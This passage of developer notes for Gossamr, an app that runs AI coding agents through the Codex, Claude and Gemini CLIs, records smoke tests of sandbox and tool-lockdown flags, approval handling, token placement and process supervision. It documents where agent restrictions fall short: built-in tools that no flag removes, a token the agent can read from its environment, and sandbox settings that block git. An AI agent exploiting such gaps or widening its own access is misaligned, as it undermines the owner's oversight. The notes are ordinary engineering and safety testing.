Each works in a scratch repository whose remote is a local bare repository. It only reads the login and compares it before and after. The app's tests keep the app's data, its vault and the clones in temp folders, never `~/Gossamr`.

## Fixtures

`src-tauri/test-fixtures/agents/` holds hand-sanitised files that follow the field structure above, with neutral names and paths: `agents-2.1.286.json` (working, blocked with a question, permission-waiting, done, stopped, an old blocked session, two interactive), `agents-unknown.json` (unknown state, unknown fields, mistyped fields, non-objects), `state-question.json`, `state-permission.json`, `state-done.json`, `state-old-2.1.236.json`, `timeline.jsonl`. Only the two `agents-*.json` files are still read by a test. They were written from the shapes recorded in the plan and checked against the scratch run's output, not copied from the person's own sessions, which were not read. `intent` and `providerEnv` appear in them with marker text so tests prove they are never read.

## Fake `claude`

`crates/harness/test-support/fake-claude.sh` (`harness::testing::FAKE_CLAUDE`) stands in for the sign-in check and the old background commands; the harness's drivers are tested with `wire-replay` and `fake-codex-app-server`. It is driven by `FAKE_CLAUDE_SCENARIO` (a `key=value` file; its keys are listed at the top of the script). It keeps sessions and `jobs/<id>/` files next to the scenario, records every call's cwd and arguments in `calls.log` and the names of its environment variables in `env.last`.

## Historical: session names

A harness session has no title from Gossamr; only `move_to_harness` still looks for this one. Gossamr titled every `--bg` session it started `Gossamr: <ticket key> <kind>` (for example `Gossamr: CE-773 investigate`) so it is recognisable in `claude agents`, `claude attach` and the desktop sessions. `--name` carries the title; `--worktree`, the folder and the `worktree-<slug>` branch keep the plain slug, and the run spec and its digest are untouched (the prefix is added where the launch request is built). Verified on 2.1.286 by `real_prefixed_session_name_is_listed_unchanged_and_the_worktree_keeps_the_slug` (ignored, scratch config): a colon and a space in `--name` arrive as one argument, the `backgrounded \u00b7 <id> \u00b7 <name>` line prints the name whole, `claude agents --json` returns it unchanged, and the worktree and branch use the slug. Nothing reads a session's name to find a run: runs are matched by worktree path or short id, `--resume` keeps the saved name, and the `name` fields of the listing and of the launch output are not used outside tests. Sessions started before this keep their old titles.

## Codex smoke test (step c0 of docs/connections-proposal.md)

Status: **run on 2 Nov 2026** with codex-cli 0.165.0-alpha.1.2 and the owner's ChatGPT login, in a throwaway repo, with a small model (`-m gpt-6-luna`, the cheapest-looking name in the model list). The owner confirmed the decisions at the end on 2 Nov 2026. Builders still do not re-run this section.

The CLI is bundled inside ChatGPT.app and is not on PATH: `/Applications/ChatGPT.app/Contents/Resources/codex-cli/bin/codex`. Gossamr's Codex binary discovery must also look there (and in `~/Applications`), and prefer a copy on PATH. An older copy, 0.100.0, sits in `/Applications/Conductor.app/Contents/Resources/bin/codex`; it was not used.

Differences from the commands below: every `codex exec` needs `</dev/null` when run from a script, or it waits on stdin ("Reading additional input from stdin..."). The `--ignore-user-config` flag exists on `exec` and on `exec resume`. There is no `timeout` command on macOS. Real event names: `mcp_tool_call` (status `failed` or `completed`) and `command_execution`. `codex delete --force <uuid>` removes a test session.

Record first: `codex --version`, the date, and how you signed in (`codex login` with ChatGPT, or an API key).

Setup, once:

```
export SCRATCH=$(mktemp -d)
git init -q "$SCRATCH/repo" && cd "$SCRATCH/repo" && git commit -q --allow-empty -m init
export CODEX_HOME=$SCRATCH/codex-home   # a throwaway folder, so your own ~/.codex stays out of the test
mkdir -p "$CODEX_HOME"
codex login
```

Put a hook-free `config.toml` with one MCP server of your own in `$CODEX_HOME`, so C1 can show whether it leaks. Delete `$SCRATCH` at the end.

### The checks

| # | Row in 8.1 | What to run | Passes when | Result |
|---|---|---|---|---|
| C1 | Pip lockdown: MCP tools only | `codex exec --json --skip-git-repo-check --ignore-user-config --sandbox read-only -c features.shell_tool=false -C "$SCRATCH/repo" "Run the shell command ls / and tell me what it printed. If you have no shell tool, say NO SHELL."` Then ask it to list every tool it has, and to read a file by path. Run it again without `--ignore-user-config` to see the difference. | The events hold no `command_execution` item. The model reports no shell and no file, patch or web tool. The MCP server from `$CODEX_HOME/config.toml` is absent with `--ignore-user-config` and present without it. | codex-cli 0.165.0-alpha.1.2, 2 Nov 2026, ChatGPT login. **Pass with extra flags.** `--ignore-user-config --sandbox read-only -c features.shell_tool=false`: no `command_execution` item, and the model says NO SHELL. Its tool list still held `apply_patch`, `web__run`, `view_image`, image generation, MCP resource tools, goals and `collaboration.*`. Adding `-c web_search=disabled` and `--disable` for `multi_agent`, `image_generation`, `view_image`, `apps`, `goals`, `browser_use`, `in_app_browser`, `plugins`, `hooks` left only `exec`, `wait`, `request_user_input`, `clock.sleep` and `collaboration.*`. `exec` is a script tool; asked to run `ls /` it failed with `tools.exec_command is not a function`. This does not meet rule 3 (see the decision below). Without `--ignore-user-config` the owner's `node_repl` MCP server appeared (as `mcp__cua_repl.js`); with the flag it did not. I did not find which single `--disable` removes `apply_patch`. The `collaboration.*` tools cannot be disabled by any flag I tried. |
| C2 | MCP calls without a human | Add a stdio test server: `-c 'mcp_servers.t.command="npx"' -c 'mcp_servers.t.args=["-y","@modelcontextprotocol/server-everything"]'`. Ask for its `echo` tool. Run once as is, and once with `-c 'mcp_servers.t.default_tools_approval_mode="approve"'`. | Without the key the call is cancelled. With it the call finishes and its result is in the events. Write down the event name and status of each. | codex-cli 0.165.0-alpha.1.2, 2 Nov 2026, ChatGPT login. **Pass.** Local stdio server `t` with an `echo` tool. Without the key: the event `mcp_tool_call` ends `failed` with "MCP tool call requires approval, but approval policy is never" (not "cancelled"). With `-c 'mcp_servers.t.default_tools_approval_mode="approve"'`: `mcp_tool_call` ends `completed` and the result is in the events. Used a 20-line Python server, not `server-everything`. |
| C3 | System prompt | `-c 'developer_instructions="End every reply with the word PINEAPPLE."'`. Also try `-c model_instructions_file=<abs path>`. Then resume the thread (C5) and check the instruction still applies. | The reply ends with PINEAPPLE, with and without `--ignore-user-config`, and after a resume. Write down which key works and whether the other one is safe to use. | codex-cli 0.165.0-alpha.1.2, 2 Nov 2026, ChatGPT login. **Pass, with a caveat.** `-c developer_instructions="..."` ended replies with PINEAPPLE with and without `--ignore-user-config`, and on `exec resume` when passed again. `-c model_instructions_file=<abs path>` also worked (MANGO). A resume that did not pass the key still ended with PINEAPPLE, so either the instruction is stored in the thread or the model copied the earlier replies; not separated. Gossamr should pass the key on every turn. `model_instructions_file` replaces the base instructions, so `developer_instructions` is the safer key. |
| C4 | Survives Gossamr quitting | macOS has no `setsid` command. Start in a Terminal window: `perl -MPOSIX -e 'POSIX::setsid(); exec @ARGV' codex exec --json ... "Wait 60 seconds with sleep 60, then say DONE" > "$SCRATCH/events.jsonl" 2>&1 & echo $! > "$SCRATCH/pid"` with `--sandbox workspace-write`. Close the window at once. | `kill -0 $(cat "$SCRATCH/pid")` still succeeds, and `events.jsonl` ends with `turn.completed` and DONE. Write down whether the pid is the `codex` node launcher or the real binary, because Gossamr records one pid. | codex-cli 0.165.0-alpha.1.2, 2 Nov 2026, ChatGPT login. **Pass.** Started with `perl -MPOSIX -e 'POSIX::setsid(); exec @ARGV'` from a shell that then exited. The process was still alive afterwards, and `events.jsonl` ended with `turn.completed` and DONE. The pid is the real binary (`.../codex-cli/CodexCLI.app/Contents/MacOS/codex`), not a node launcher. I could not close a Terminal window from here, so this proves survival of the parent shell, not of the Terminal. Stderr showed `ERROR codex_core::session: failed to record rollout items: thread <id> not found` at the end of the run. |
| C5 | Message a running agent | Start a long turn as in C4 and note the `thread_id` from `thread.started`. Send SIGINT to the pid. Then run `codex exec resume <thread id> --json "Also say HELLO at the end."` in the same folder. | The first process exits on SIGINT with its events intact. The resume keeps the earlier context, reports the same thread id, and does not need the sandbox flags again (or does: write down which). If SIGINT leaves the process running, try SIGTERM and write that down. | codex-cli 0.165.0-alpha.1.2, 2 Nov 2026, ChatGPT login. **Pass.** SIGINT during a long command: the process exited within 6 seconds, the events kept `thread.started` and the first reply, and there was no `turn.completed` or interrupt event. No `sleep` was left behind. `codex exec resume <thread id> --json --skip-git-repo-check --ignore-user-config "..."` reported the same thread id and recalled the earlier reply. It was run without sandbox flags; I did not check which sandbox that resume used. SIGTERM was not needed. The SIGINT exit code was not recorded. |
| C6 | Commit and push from the worktree | Clone a throwaway GitHub repo you own. `git worktree add ../wt -b smoke`. In `../wt` run `codex exec --json --sandbox workspace-write "Create a file, commit it, push the branch."`, then again with `--sandbox danger-full-access`, then with `workspace-write` plus `-c 'sandbox_workspace_write.network_access=true'` and `-c 'sandbox_workspace_write.writable_roots=["<clone>/.git"]'`. | Write down, for each setting, whether the commit and the push worked and what error came back. A worktree keeps its git data under the main clone's `.git/worktrees/`, which sits outside the worktree, so expect the first setting to fail at the commit. | codex-cli 0.165.0-alpha.1.2, 2 Nov 2026, ChatGPT login. **Only the full-access setting works.** Against a local bare remote (a path, not GitHub; no GitHub repo was created). `workspace-write`: `git add` failed with `Unable to create '<clone>/.git/worktrees/<name>/index.lock': Operation not permitted`. `danger-full-access`: add, commit and push all worked. `workspace-write` with `network_access=true` and `writable_roots=["<clone>/.git"]`: add and commit still failed, and the push was rejected (`unable to create temporary object directory`). With `writable_roots=["<clone>"]` `git add` still failed. A push to real GitHub over the network was not tried. |

Also write down anything else you saw: login prompts, folder-trust questions, warnings on stderr, the shape of `thread.started`, `item.*` and `turn.completed`, and whether `-o <file>` holds the final answer.

### Decisions

These are the two outputs of c0. Later steps read them from here.

| Decision | Rule | Answer |
|---|---|---|
| Pip may run on Codex | Yes only if C1, C2 and C3 all pass and each lockdown flag has a name Gossamr can test (rule 3). If not, Codex runs agents only and c2 is skipped. | Confirmed by the owner on 2 Nov 2026: **Codex runs agents only; c2 is skipped, and Pip stays on Claude.** C2 and C3 pass. C1 does not meet rule 3 (no built-in tools): even with every flag in the C1 result, the built-ins `exec` (a script tool), `wait`, `request_user_input`, `clock.sleep` and `collaboration.*` remain, and no testable flag removes them. C1 passes the shell test only because `exec` fails with `tools.exec_command is not a function`. Allowing Pip on Codex needs rule 3 to change. |
| Sandbox for agents | The narrowest setting from C6 that can commit and push. If none can, say that Gossamr commits and pushes for the agent. | Confirmed by the owner on 2 Nov 2026: **pass no `--sandbox` flag, so the person's own Codex config decides.** This keeps AGENTS.md rule 4 (no restricting flags, agents push with the person's own credentials). C6 shows what that means: `workspace-write` cannot commit in a worktree, and only `danger-full-access` can commit and push. Two other options would need rule 4 and its tests in `src-tauri/src/runs/cli.rs` to change, and the owner did not choose them: Gossamr passes `--sandbox workspace-write` and commits and pushes itself with the connection's login (which can be another account), or Gossamr passes `--sandbox danger-full-access` for an unsandboxed agent in its own worktree. |

Codex is a beta provider (owner decision, 2 Nov 2026). Its row, sheet and picker entries carry a Beta label, and nothing is hidden behind a switch. Codex rows show with Beta from r14a. **+ Add** offers Codex from r14a. Agents run on it, never Pip (c3 to c6, built as X01 to X10 in `docs/plan-codex-runner.md`).

### Finding `codex` and its models (step c1)

Seen on 2 Nov 2026 with codex-cli 0.165.0-alpha.1.2. Gossamr's code relies on each of these.

- **Where the binary is.** `codex` is not on the owner's PATH. ChatGPT.app bundles it at `/Applications/ChatGPT.app/Contents/Resources/codex-cli/bin/codex`, a 328-byte `sh` wrapper that runs `../CodexCLI.app/Contents/MacOS/codex`. Conductor.app bundles an older one at `Contents/Resources/bin/codex`. `find_binary` looks, in order, at the fixed install paths, the PATH of the captured shell, then `Contents/Resources/codex-cli/bin/codex` and `Contents/Resources/bin/codex` inside the apps in `/Applications` and `~/Applications`, ChatGPT.app first. A copy the person put on PATH wins over a bundled one.
- **Stdin.** Gossamr closes stdin on every `codex` it runs. `codex exec` waits on an open stdin, and the model list command is run the same way.
- **`codex debug models`.** It prints one JSON object, `{"models": [...]}`, about 745 KB because each entry holds the model's full instructions. It ran with an empty `CODEX_HOME` and no login, so it reads a catalog and does not ask the account. Gossamr reads only `slug`, `display_name`, `visibility` and `priority`. Entries are kept only when `visibility` is the string `list` (`hide` was seen), so a renamed or missing field drops the entry, and lower `priority` comes first. Each entry also has `supported_reasoning_levels`, which includes `ultra`, a level outside Gossamr's `EFFORTS`. Agents pass no effort, so nothing reads it yet.
- **If it fails.** A non-zero exit, output that is not this shape, more than 8 MB, or no answer in 20 seconds gives the built-in list. A failed ask is tried again after a minute and a good one after ten.
- **Not used here.** `codex delete --force <uuid>` and the MCP approval key `default_tools_approval_mode="approve"` (C2) matter from c4 on, when Gossamr starts and removes Codex sessions.

## Historical: Codex runner (steps X04 to X08 of docs/plan-codex-runner.md)

Codex runs go through the harness now (see "Codex runs on the harness"). `runs/codex/`, its run folder and the tests named here are gone.

Read from the code on `main` after X05 and from the 0.166 binary's help and strings (codex-cli 0.166.0-alpha.5.1, 3 Nov 2026). Nothing in this section was run against a real login; the owner check at the end does that.

### The command line

`runs/codex/launch.rs` (`exec_args`) starts turn 1 as:

```
codex exec --json -C <worktree> -o <run folder>/final.txt [-m <model>]
  [-c mcp_servers.gossamr.url="<url>"]
  [-c mcp_servers.gossamr.bearer_token_env_var="GOSSAMR_MCP_TOKEN"]
  [-c mcp_servers.gossamr.default_tools_approval_mode="approve"]
  [-c mcp_servers.gossamr.tool_timeout_sec=600]
  -c developer_instructions="<guard>" -- <prompt>
```

The `mcp_servers.gossamr.*` keys are left out when the run has no tools offer. There is no `--sandbox`, no approval flag, no `--ignore-user-config` and no `--skip-git-repo-check`: the person's own Codex config decides. stdin is null, the process leads its own session (`setsid`), and its stdout and stderr go to files in the run folder. Tests: `a_codex_launch_passes_the_server_the_approval_the_tool_timeout_and_the_guard_and_no_sandbox`, `a_codex_launch_with_no_offer_leaves_out_the_server_and_the_token`, `the_chosen_model_is_passed_with_m`.

### The tool timeout

Codex cuts an MCP tool call at the server's `tool_timeout_sec`, in seconds. The key name is in the 0.166 binary's strings and in Codex's source (`McpServerConfig.tool_timeout_sec`). Its default is 300 s, below `ASK_WAIT` (9 minutes), so without the key every `ask` held longer than 5 minutes is cut. Gossamr passes `AGENT_CALL_TIMEOUT_MS / 1000`, 600, on every turn, and the existing check that `AGENT_CALL_TIMEOUT_MS` exceeds `ASK_WAIT` covers both CLIs. The launch test above checks the argument. Whether the held call really survives 5 minutes is part of the owner check.

### The token and the environment

The token is in `GOSSAMR_MCP_TOKEN` of the `codex` process only, set after `RunEnv::apply` (which clears the environment first). It is in no argument and no file. Test: `the_mcp_token_is_in_the_codex_environment_and_in_no_argument` (it also checks the run folder and the `Debug` output of the session and the request).

Codex hands its environment to the commands the agent runs. `shell_environment_policy.ignore_default_excludes` defaults to true (`codex-rs/config/src/shell_environment_policy.rs`), so variables with `TOKEN` in the name are not filtered. The agent and what it runs can read the token, as they can read Claude's 0600 file. It reaches only that run's four tools and stops working when the run ends. Hiding it would need `-c shell_environment_policy.exclude=[...]`, which would replace the person's own list, so Gossamr does not. Child output that quotes the token can reach the run folder (#399); `redact` masks `gsr_` tokens in what Gossamr stores.

### The run folder and the pid

Each run has `<data dir>/agents/runs/<run id>/`, mode 0700, with files 0600 made by `create_new`: `events-<n>.jsonl` (stdout of turn n), `stderr-<n>.log`, `final.txt` (`-o`), `exit-<n>` (the exit code, written by the task that waits on the child) and `process-<n>.json` (`{pid, started}`, written right after the spawn, before the thread is named). Tests: `a_codex_launch_makes_the_worktree_and_run_folder_and_records_the_thread_and_a_live_process`, `a_codex_launch_writes_process_1_json_before_thread_started`.

Other files: `short-id` (the 8-hex id Gossamr minted, written at launch; every later action finds the folder by it), `asked-<n>` (the question of a held `ask` in turn n, removed when it is answered or the run stops), `terminal` (the run was handed to Terminal) and `terminal-seen` (a `codex` process on the thread was seen after that). A resume or an answer starts the next turn in the same folder. When the sweep has removed the folder of a run that ended more than 6 hours ago, a resume makes it again with the run's id, its same `short-id` and the model the run froze, and an attach opens `codex resume` without it. Tests: `a_message_to_a_finished_codex_run_whose_folder_was_swept_makes_the_folder_again_and_reads_working`, `a_resume_after_the_folder_was_swept_keeps_the_model_the_run_was_started_on`, `attach_to_a_codex_run_whose_folder_was_swept_still_opens_codex_resume`, `after_attach_a_codex_run_stays_stopped_until_terminal_runs_then_reads_done_carried_on_in_terminal`.

A pid alone is not trusted. `started` is the process start time in seconds (`proc_pidinfo(PROC_PIDTBSDINFO)` on macOS), and `runs/codex/process.rs` sends a signal only when the pid still answers and started when the run says. Tests: `a_reused_pid_is_not_the_run_s_process`, `a_process_start_time_does_not_change_while_it_runs`.

### Events read

A launch waits up to 60 seconds for the first `thread.started` line in `events-1.jsonl` and takes its `thread_id` as the run's `session_id`. If the process exits first, the last line of stderr (secrets masked) is the failure, and the worktree and folder are undone. Tests: `a_codex_launch_that_never_names_a_thread_fails_and_stops_the_process`, `stderr_in_a_failed_launch_has_its_secrets_masked`. The other event types (`item.*`, `turn.completed`, `mcp_tool_call`, `command_execution`) are read by the tracker in X06.

### Stopping

c0 check C5: SIGINT to a running `codex exec` ended it within 6 seconds with its events intact, and left no `turn.completed`. In the ChatGPT.app copy the pid is the real binary, not a node launcher (C4). A copy installed through npm may run as a `node` launcher; that is not checked. X08 stops with SIGINT, then SIGKILL to the process group after `stop_wait`, and sends nothing to a pid that is no longer the run's. Stop all allows a Codex stop `stop_wait` plus the kill settle time plus a second (`stop_budget`), so a codex that ignores SIGINT is killed and the run reads Stopped. Test: `stop_all_kills_a_codex_run_that_ignores_sigint_and_stores_it_stopped`.

### Answering, messaging, attaching and cleaning up

An answer or a message resumes the thread: `codex exec resume <thread uuid> --json -o final.txt` with the launch's `-m` and `-c` keys, a fresh token in `GOSSAMR_MCP_TOKEN`, and the reminder plus the text after `--`. `exec resume` takes no `-C`, so the process runs in the worktree. It writes `events-<n+1>.jsonl` and `process-<n+1>.json`, and only once the new process has started does it remove `asked-<n>`, `terminal` and `terminal-seen`. A resume that fails to start removes the files of its own turn and keeps `asked-<n>`, so the run still shows its question. Tests: `an_answer_to_a_codex_run_resumes_the_same_thread_with_a_new_process_and_the_reminder`, `a_failed_codex_resume_keeps_the_asked_file_and_removes_its_own_turn_files`.

Attach stops the `exec`, writes `terminal` and opens `codex resume <thread uuid>` in Terminal. The script holds no token, so that session has no Gossamr tools. While a `codex` process with the thread id in its arguments is alive, a message or an answer is refused. Test: `attach_stops_the_codex_turn_then_opens_codex_resume_with_no_token_in_the_script`.

Clean-up stops a live process, removes the worktree and branch with git (unpushed work stays, and a clone outside `~/Gossamr/agents` is refused), then runs `codex delete --force <thread uuid>`. A launch that fails after making its branch deletes it with `git update-ref -d <ref> <tip>`, so a branch that has moved on since is kept. Tests: `cleaning_up_a_codex_run_removes_its_worktree_branch_folder_and_saved_session`, `unpushed_codex_work_keeps_its_worktree_in_git_s_words`.

### The sandbox

With no `--sandbox` flag, `codex exec` uses approval `never`, so a command the sandbox blocks fails and nothing asks. Under `workspace-write` the agent can edit files in its worktree but `git add` fails with `Unable to create '<clone>/.git/worktrees/<name>/index.lock': Operation not permitted`, and a push is rejected with `unable to create temporary object directory` (C6). Only `danger-full-access` commits and pushes. The Codex guard adds "If your sandbox stops git from committing or pushing, stop and say so in your report." (`CODEX_GUARD`).

### Commands in 0.166 that Gossamr does not use

`codex agents` (agent sessions on a shared local app-server daemon), `codex queue --thread <id> --message <text> [--resume]` and `exec --worktree`. c0 did not check them, and the runner builds on the `exec` path c0 checked. A daemon path could later replace Gossamr's own process supervision; the `RunBackend` trait keeps that change inside `runs/codex/`.

### Owner check, once, with a real Codex login

Not run yet. Use a scratch `CODEX_HOME`, a throwaway repo and a small model. Record the version, the date and how you signed in.

- Version: ______  Date: ______  Login: ______
- [ ] Launch an agent. `events-1.jsonl` has `thread.started`, and `process-1.json` holds a pid that is the real binary.
- [ ] Have it call `ask` and wait longer than 5 minutes. The call is still held (this proves `tool_timeout_sec`). Then answer it.
- [ ] Open the run in Terminal. The `exec` stops, `codex resume <thread>` starts, and no second writer exists.
- [ ] Stop a run with SIGINT and check no child process is left.
- [ ] Clean up the run. The worktree, branch, run folder and thread (`codex delete --force <uuid>`) are gone.
- [ ] Check the ChatGPT.app copy and, if installed, an npm copy: does SIGINT to the pid end the real process?

## Codex runs on the harness (H12, codex-cli 0.171.0, 29 Nov 2026)

From `cargo test -p gossamr -- --ignored codex_on_harness_real`, on the owner's own `~/.codex` login with its own settings, in a scratch clone whose remote is a local bare repository. The run went `launching -> working -> needsPermission -> working -> needsAnswer -> working -> needsPermission -> working -> needsPermission -> working -> done`.

- Under this login's settings every write outside a plain read came to Needs you: `git fetch origin main` and `git add NOTES.md && git commit -m ...` each as an `item/commandExecution/requestApproval`, and the edit of NOTES.md through `apply_patch` as an `item/fileChange/requestApproval`. A command comes as `/bin/zsh -lc '<line>'`, with `commandActions` holding the line alone.
- A command's request lists `availableDecisions`: `accept`, `acceptWithExecpolicyAmendment` (with the amendment Codex proposes, which would allow the same command from then on) and `cancel`. Gossamr answers only `accept` or `decline`.
- The worktree edit's request had `grantRoot: null` and its item's `changes` (path, `kind` and a unified `diff`), so it could be allowed. No request in this run asked for a root, so what `accept` does with a `grantRoot` is still not shown, and such a request stays deny-only.
- Asked to edit with "your patch tool (apply_patch), not a shell command", Codex did. Without that it wrote the file with `printf ... > NOTES.md` under an escalation, which a reader cannot check as an edit of one file.
- `~/.codex` held the same files before and after, apart from Codex's own run records (its `logs_`, `state_` and `thread_history_` databases, `models_cache.json`, `shell_snapshots/`, `thread-writer-locks/` and their write-ahead files). No `config.toml` was written.

## Gemini runs on the harness (H13, agy 1.5.14, 29 Nov 2026)

From `cargo test -p gossamr -- --ignored gemini_on_harness_real`, on the owner's own agy login (its usual setup, `~/.gemini`), in a scratch clone whose remote is a local bare repository. The passing run went `launching -> working -> needsPermission -> working -> needsAnswer -> working -> needsPermission -> working -> needsPermission -> working -> needsPermission -> working -> done`.

- In agy's default mode every command and edit came to Needs you as `session/request_permission`: `run_command` with `CommandLine` (a `git fetch origin main && git status && ...` check, the commit, then a `git status && git show HEAD`), and `edit_file` with `Path`, `Target` and `Replacement`. agy chose a different read-only git check each run (`git log --oneline -n 3 HEAD origin/main`, `git rev-list --left-right --count HEAD...origin/main`, `git rev-list --count HEAD..origin/main`), so the test allows by kind: an edit inside the worktree, and git on the worktree's own repository with no other repository, config or path outside it, and no push. Each was answered `allow_once`. The calls to Gossamr's own tools (`mcp_<name>_ask`, `mcp_<name>_result`) were allowed by the driver, by exact name, and never reached Needs you.
- Told that its answer comes as the next message, agy asked through `ask`, wrote that it was waiting, and ended its turn once the call returned "question pending" (about 180 s after it asked: the harness holds the call up to agy's cut). The answer then went in as the next prompt, and agy carried on from it.
- agy writes a folder per session in `~/.gemini/antigravity-cli/mcp/<endpoint name>/`, one file per tool of the endpoint (`ask.json`, `read_ticket.json`, `read_workstream.json`, `result.json`, a few hundred bytes each). Their contents were not read, so **it is not yet known whether they hold the session's token** as well as its tool list. The endpoint's name is new each session, so the folders pile up, one per session; agy does not remove them, and Gossamr leaves the login's folder alone.
- Otherwise `~/.gemini` changed only in agy's own session records: `conversations/`, `brain/`, `annotations/`, `implicit/`, `conversation_summaries.db`, `jetbox_summaries_proto.pb`, `log/` and the times of `bin/agentapi`, `cache/onboarding.json` and the empty `crashes/`. No settings or credential file changed. The snapshot is of names, sizes and times only.
- agy has no status command (H0), so Settings reads an installed agy as ready and names no account; a signed-out agy answers `session/new` "Authentication required", which the driver reports as signed out. agy has no command to resume a session in Terminal, so a Gemini run is never handed over.
